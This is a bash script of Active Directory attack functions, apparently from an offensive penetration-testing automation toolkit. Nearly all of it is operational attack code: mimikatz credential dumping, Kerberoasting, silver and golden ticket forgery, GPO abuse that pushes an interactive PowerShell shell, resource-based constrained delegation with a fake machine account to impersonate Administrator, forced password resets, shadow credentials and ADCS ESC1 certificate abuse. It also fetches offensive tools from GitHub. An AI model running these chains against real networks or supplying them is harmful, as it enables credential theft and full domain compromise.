#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

perform_kerberoast_rubeus() {
    if [[ -z "$hash_file" ]]; then
        hash_file="hashes.kerberoast"
    fi
    download_rubeus
    echo '.\Rubeus.exe kerberoast /outfile:'$hash_file';'
    upload_file $hash_file
}

perform_silverticket_windows() {
    if [[ -z "$username" ]] || [[ -z "$domain" ]] || [[ -z "$target_hostname" ]]; then
        echo "Username, domain, and target IP/host address must be set before running SilverTicket command."
        return 1
    fi
    if [[ -z "$target_service" ]]; then
        target_service="http"
    fi
    if [[ -z "$mimikatz_log" ]]; then
        mimikatz_log="mimikatz_silverticket.log"
    fi
    echo '$sid = whoami /user | findstr '$username' | ForEach-Object {$parts = $_.Split('"' '"'); $parts[1]} | ForEach-Object {$last_index=$_.LastIndexOf('"'-'"'); $_.Substring(0,$last_index)}'
    echo '.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit > '"$mimikatz_log"';'
    echo '$mimikatz_log = Get-Content '$mimikatz_log' -Raw;'
    echo '$matches = $mimikatz_log | Select-String -Pattern "(?s)iis_service.*?SHA1"'
    echo '$ntlm_hash = $matches.Matches.Value | findstr NTLM | ForEach-Object {$last_index=$_.LastIndexOf('"':'"'); $_.SubString($last_index+2)}'
    echo '$username = "'$username'"'
    echo '$domain = "'$domain'"'
    echo '$target = "'$target_hostname'"'
    echo '$target_service = "'$target_service'"'
    echo '.\mimikatz.exe "kerberos::golden /sid:$sid /domain:$domain /ptt /target:$target /service:$target_service /rc4:$ntlm_hash /user:$username" exit'

}

perform_impacket_silverticket() {
    output=$(run_impacket_lookupsid)
    domain_sid=$(echo "$output" | grep -oP 'Domain SID is: \K[^:]+')

}


perform_golden_ticket_windows() {
    target_username=krbtgt
    if ! get_ntlm_hash_from_mimikatz_log_lsadump; then
        echo "Failed to extract NTLM hash for $target_username."
        return 1
    fi
    if [[ -z "$domain_sid" ]]; then
        echo "Domain SID is not set, cannot create golden ticket."
        return 1
    fi
    if [[ -z "$ntlm_hash" ]]; then
        echo "NTLM hash is not set, cannot create golden ticket."
        return 1
    fi
    get_mimikatz
    get_psexec
    echo '.\mimikatz.exe "kerberos::purge" exit'
    echo '.\mimikatz.exe "kerberos::golden /user:'$username' /domain:'$domain' /sid:'$domain_sid' /'$target_username':'$ntlm_hash' /ptt" exit'
}

perform_golden_ticket_linux() {
    run_impacket_golden_ticket
}

perform_gpo_changeowner_windows_command() {
    get_perform_gpo_changeowner_windows_command

}

get_perform_gpo_changeowner_windows_command() {
    if [[ -z "$gpo_owner_username" ]] || [[ -z "$gpo_owner_password" ]] || [[ -z "$target_gpo" ]]; then
        echo "GPO owner username, password, and target IP address must be set before running GPO abuse."
        return 1
    fi
    if [[ -z "$target_username" ]]; then
        echo "Target username must be set before running GPO abuse."
        return 1
    fi
    get_powerview
    echo "\$SecPassword = ConvertTo-SecureString '$gpo_owner_password' -AsPlainText -Force"
    echo "\$Cred = New-Object System.Management.Automation.PSCredential('$domain\\$gpo_owner_username', \$SecPassword)"
    echo "Set-DomainObjectOwner -Credential \$Cred -Identity '$target_gpo' -OwnerIdentity $domain\\$target_username"
}

perform_gpo_abuse_linux() {
    if [[ ! -d "gpo_abuse" ]]; then
        echo "Creating gpo_abuse directory..."
        mkdir -p "gpo_abuse"
    fi
    if [[ -z "$gpo_owner_username" ]] || [[ -z "$gpo_owner_password" ]] || [[ -z "$gpo_id" ]]; then
        echo "GPO owner username, password, and GPO id must be set before running GPO abuse."
        return 1
    fi
    if [[ -z "$dc_ip" ]]; then
        echo "DC IP address must be set before running GPO abuse."
        return 1
    fi
    if [[ ! -d pyGPOAbuse ]]; then
        git clone https://github.com/Hackndo/pyGPOAbuse.git
    fi
    if [[ -z "$cmd" ]]; then
        echo "Command file already exists, skipping command generation."
    else
        cmd=$(get_powershell_interactive_shell)
    fi
    pushd pyGPOAbuse || exit 1
    python3 pygpoabuse.py $domain/$gpo_owner_username:$gpo_owner_password -gpo-id $gpo_id -command "$cmd" -dc-ip $dc_ip -f
    popd || exit 1
}

perform_rbcd_linux() {
    if [[ -z "$controlled_computer_name" ]]; then
        echo "Assuming you don't have a controlled computer name"
    fi
    if [[ -z "$controlled_computer_pass" ]]; then
        echo "Assuming you don't have a controlled computer password"
    fi
    if [[ -z "$domain" ]] || [[ -z "$username" ]]; then
        echo "Domain, username, password must be set before running RBCD."
        return 1
    fi
    if [[ -z "$password" ]] && [[ -z "$ntlm_hash" ]]; then
        echo "Password or NTLM hash must be set before running RBCD."
        return 1
    fi
    if [[ -z "$target_computer" ]]; then
        echo "Target computer must be set before running RBCD."
        return 1
    fi
    if [[ -z "$dc_ip" ]]; then
        echo "DC IP address must be set before running RBCD."
        return 1
    fi
    local credentials="$domain/$username"
    if [[ ! -z "$password" ]]; then
        credentials="$credentials:'$password'"
    elif [[ ! -z "$ntlm_hash" ]]; then
        credentials="$credentials -hashes :$ntlm_hash"
    fi
    if [[ ! -z "$controlled_computer_name" ]] && [[ ! -z "$controlled_computer_pass" ]]; then
        echo "Using controlled computer name: $controlled_computer_name"
    else
        controlled_computer_name='ATTACKERSYSTEM$'
        controlled_computer_pass='Summer2018!'
        addcomputer.py -computer-name "$controlled_computer_name" -computer-pass "$controlled_computer_pass" -dc-host $dc_ip -domain-netbios $domain $credentials
    fi
    if [[ -z "$msdsspn" ]]; then
        #allows us to use psexec
        msdsspn="cifs/$target_computer.$domain"
    fi
    rbcd.py -delegate-from "$controlled_computer_name" -delegate-to "$target_computer\$" -dc-ip "$dc_ip" -action 'write' $credentials
    getST.py -spn "$msdsspn" -impersonate 'Administrator' -dc-ip "$dc_ip" "$domain/$controlled_computer_name:$controlled_computer_pass"
    krb5="Administrator@$msdsspn@${domain^^}.ccache"
    krb5=$(echo "$krb5" | sed 's/\//_/g')
    export KRB5CCNAME="$krb5"
    echo "KRB5CCNAME set to $KRB5CCNAME"
    target_ip=$target_computer.$target_domain

}

perform_rbcd_windows() {

    download_powerview
    download_rubeus
    download_powermad
    echo 'New-MachineAccount -MachineAccount attackersystem -Password $(ConvertTo-SecureString 'Summer2018!' -AsPlainText -Force)'
    echo '$ComputerSid = Get-DomainComputer attackersystem -Properties objectsid | Select -Expand objectsid'
    echo '$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($ComputerSid))" '
    echo '$SDBytes = New-Object byte[] ($SD.BinaryLength)'
    echo '$SD.GetBinaryForm($SDBytes, 0)'
    if [[ -z $target_computer ]]; then
        echo "Target computer must be set before running S4U2Self impersonation."
        return 1
    fi
    echo "\$TargetComputer = \"$target_computer\""
    echo "Get-DomainComputer \$TargetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=\$SDBytes}"
    echo './Rubeus.exe hash /password:Summer2018!'
    if [[ -z $target_rc4 ]]; then
        echo "Target RC4 hash must be set before running S4U2Self impersonation."
        return 1
    fi
    if [[ -z $target_username ]]; then
        echo "Target user must be set before running S4U2Self impersonation."
        return 1
    fi
    if [[ -z $target_domain ]]; then
        echo "Target domain must be set before running S4U2Self impersonation."
        return 1
    fi
    echo "./Rubeus.exe s4u /user:attackersystem$ /rc4:$target_rc4 /impersonateuser:$target_username /msdsspn:cifs/$target_computer.$target_domain /ptt /nowrap"
    if [[ -f administrator.kirbi.base64 ]]; then
        if [[ ! -f administrator.kirbi ]]; then
            base64 -d administrator.kirbi.base64 > administrator.kirbi
        fi
        if [[ ! -f administrator.ccache ]]; then
            ticketConverter.py administrator.kirbi administrator.ccache
        fi
    fi
    export KRB5CCNAME="administrator.ccache"
    target_ip=$target_computer.$target_domain

}

perform_target_kerberoast() {
    echo "Running Kerberoasting..."
    local url="https://github.com/ShutdownRepo/targetedKerberoast/archive/refs/heads/main.zip"
    local targetedKerberoast_dir="targetedKerberoast"
    if [[ ! -d $targetedKerberoast_dir ]]; then
        echo "Downloading targetedKerberoast..."
        wget -q -O "$targetedKerberoast_dir.zip" "$url"
        unzip -q "$targetedKerberoast_dir.zip"
        mv targetedKerberoast-main "$targetedKerberoast_dir"
        rm "$targetedKerberoast_dir.zip"
    fi
    local request_user_option=""
    if [[ ! -z "$target_username" ]]; then
        request_user_option="--request-user $target_username"
    fi
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, password must be set before running"
        return 1
    fi
    if [[ -z "$dc_ip" ]]; then
        echo "DC IP address is not set. Please set it before running"
        return 1
    fi
    if [[ -z $hash_file ]]; then
        if [[ ! -z "$target_username" ]]; then
            hash_file="hashes.kerberoast.$target_username"
        else
            hash_file="hashes.kerberoast.$domain.from_$username"
        fi
    elif [[ -f $hash_file ]]; then
        echo "Hash file $hash_file already exists, skipping targetedKerberoast execution."
        return 0
    fi
    pushd "$targetedKerberoast_dir" || exit 1
    python3 targetedKerberoast.py -v -d "$domain" -u "$username" -p "$password" --dc-ip "$dc_ip" -o "$hash_file" $request_user_option
    popd || exit 1
    if [[ -f "$targetedKerberoast_dir/$hash_file" ]]; then
        cp -f "$targetedKerberoast_dir/$hash_file" .
    fi
}


#change password using powerview
perform_change_password_powerview() {
    change_password_powerview
}

change_password_powerview() {
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, and password must be set before running"
        return 1
    fi
    if [[ -z "$target_username" ]] || [[ -z "$target_password" ]]; then
        echo "You need to set the target username and password."
        return 1
    fi
    download_powerview
    echo "\$SecPassword = ConvertTo-SecureString '$password' -AsPlainText -Force"
    echo "\$Cred = New-Object System.Management.Automation.PSCredential('$domain\\$username', \$SecPassword)"
    echo "\$UserPassword = ConvertTo-SecureString '$target_password' -AsPlainText -Force"
    echo "Set-DomainUserPassword -Identity $target_username -AccountPassword \$UserPassword -Credential \$Cred"
}

#change password using samba net
perform_change_password_samba() {
    change_password_samba
}

change_password_samba() {
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, and password must be set before running"
        return 1
    fi
    if [[ -z "$target_username" ]] || [[ -z "$target_password" ]]; then
        echo "You need to set the target username and password."
        return 1
    fi
    if [[ -z "$dc_host" ]]; then
        echo "DC host is not set."
        return 1
    fi

    local samba_command="net rpc password -d 0 '$target_username' '$target_password' -U '$domain'/'$username'%'$password' -S '$dc_host'"
    echo "$samba_command"
    eval "$samba_command" | tee -a $log_dir/samba_password_change.log

}


perform_shadow_credentials_exe() {
    echo "Performing shadow credentials..."
    if [[ -z "$target_username" ]]; then
        target_username="Administrator"
        echo "No target username provided, using default $target_username"
    fi
    cp $SCRIPTDIR/../../tools/Whisker/Whisker-main/Whisker/bin/Release/Whisker.exe .
    generate_windows_download Whisker.exe
    echo ".\Whisker.exe add /target:$target_username"
}
#shadow credentials
#ca/pki needs to be setup to do this

perform_shadow_credentials() {
    local url="https://github.com/ShutdownRepo/pywhisker/archive/refs/heads/main.zip"
    local pywhisker_dir="pywhisker"
    if [[ ! -d $pywhisker_dir ]]; then
        echo "Downloading pywhisker..."
        wget -q -O "$pywhisker_dir.zip" "$url"
        unzip -q "$pywhisker_dir.zip"
        mv pywhisker-main "$pywhisker_dir"
        rm "$pywhisker_dir.zip"
    fi
    pywhisker_dir="$pywhisker_dir/pywhisker"
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, and password must be set before running"
        return 1
    fi
    if [[ -z "$target_username" ]]; then
        echo "Target username must be set before running"
        return 1
    fi
    pushd "$pywhisker_dir" || exit 1
    echo python3 pywhisker.py -d "$domain" -u "$username" -p "$password" --target "'$target_username'" --action "add"
    local result=$(python3 pywhisker.py -d "$domain" -u "$username" -p "$password" --target "'$target_username'" --action "add")
    local pfx_file=$(echo "$result" | grep -oP 'at path: \K.*')
    local pfx_password=$(echo "$result" | grep -oP 'with password: \K.*')
    popd || exit 1
    if [[ -z "$pfx_file" ]] || [[ -z "$pfx_password" ]]; then
        echo "Failed to retrieve PFX file or password."
        return 1
    fi    
    url="https://github.com/dirkjanm/PKINITtools/archive/refs/heads/master.zip"
    local pkinittools_dir="PKINITtools"
    if [[ ! -d $pkinittools_dir ]]; then
        echo "Downloading PKINITtools..."
        wget -q -O "$pkinittools_dir.zip" "$url"
        unzip -q "$pkinittools_dir.zip"
        mv PKINITtools-master "$pkinittools_dir"
        rm "$pkinittools_dir.zip"
    fi
    if [[ -z $ccache_file ]]; then
        ccache_file="${domain}_${target_username}.ccache"
    fi
    pushd "$pkinittools_dir" || exit 1
    python3 gettgtpkinit.py -cert-pfx ../$pywhisker_dir/$pfx_file -pfx-pass $pfx_password "$domain/$target_username" "$ccache_file"
    popd || exit 1
}

perform_adcsesc1() {
    if [[ -z $username ]]; then
        echo "Username is not set. Please set it before running"
        return 1        
    fi
    if [[ -z $domain ]]; then
        echo "Domain is not set. Please set it before running"
        return 1        
    fi
    if [[ -z $password ]]; then
        echo "Password is not set. Please set it before running"
        return 1        
    fi
    if [[ -z $dc_ip ]]; then
        echo "DC IP is not set. Please set it before running"
        return 1        
    fi
    PATTERN="*Certipy.txt"
    if find . -maxdepth 1 -name "$PATTERN" | grep -q .; then
        echo "Found existing Certipy data files."
    else
        echo "No existing Certipy data files found."
        echo "Running certipy-ad find to collect AD CS data..."
        certipy-ad find -u $username@$domain -p "$password" -dc-ip $dc_ip -vulnerable -enabled
    fi
    file=$(find . -maxdepth 1 -name "$PATTERN" | head -n 1)
    if [[ -f "$file" ]]; then
        echo "$file already exists, skipping AD CS data collection."
        ca_name=$(cat "$file" | grep 'CA Name' | awk -F': ' '{print $2}')
        echo "Using CA Name: $ca_name"
        if [[ -z $template_name ]]; then
            template_name=$(cat "$file" | grep 'Template Name' | awk -F': ' '{print $2}')
            echo "Using Template Name: $template_name"
        fi
    else
        echo "No existing AD CS data found, proceeding with data collection."
        return 1
    fi
    if [[ -z $ca_name ]]; then
        echo "CA name is not set. Please set it before running"
        return 1        
    fi    
    if [[ ! -f "adcs_esc1_req.cer.pfx" ]]; then
        echo "No existing certificate request found, proceeding with request."
        local command="certipy-ad req -dc-ip $dc_ip -u $username@$domain -p \"$password\" -ca $ca_name -target $target_ip -template $template_name -upn administrator@$domain -out adcs_esc1_req.cer"
        echo "$command"
        eval $command
    else
        echo "Certificate request already exists, skipping request generation."
    fi
    if [[ ! -f 'administrator.ccache' ]]; then
        echo "No existing ccache file found, proceeding with ticket generation."
        certipy-ad auth -pfx adcs_esc1_req.cer.pfx -dc-ip $dc_ip
    else
        echo "Ccache file already exists, skipping ticket generation."
    fi
}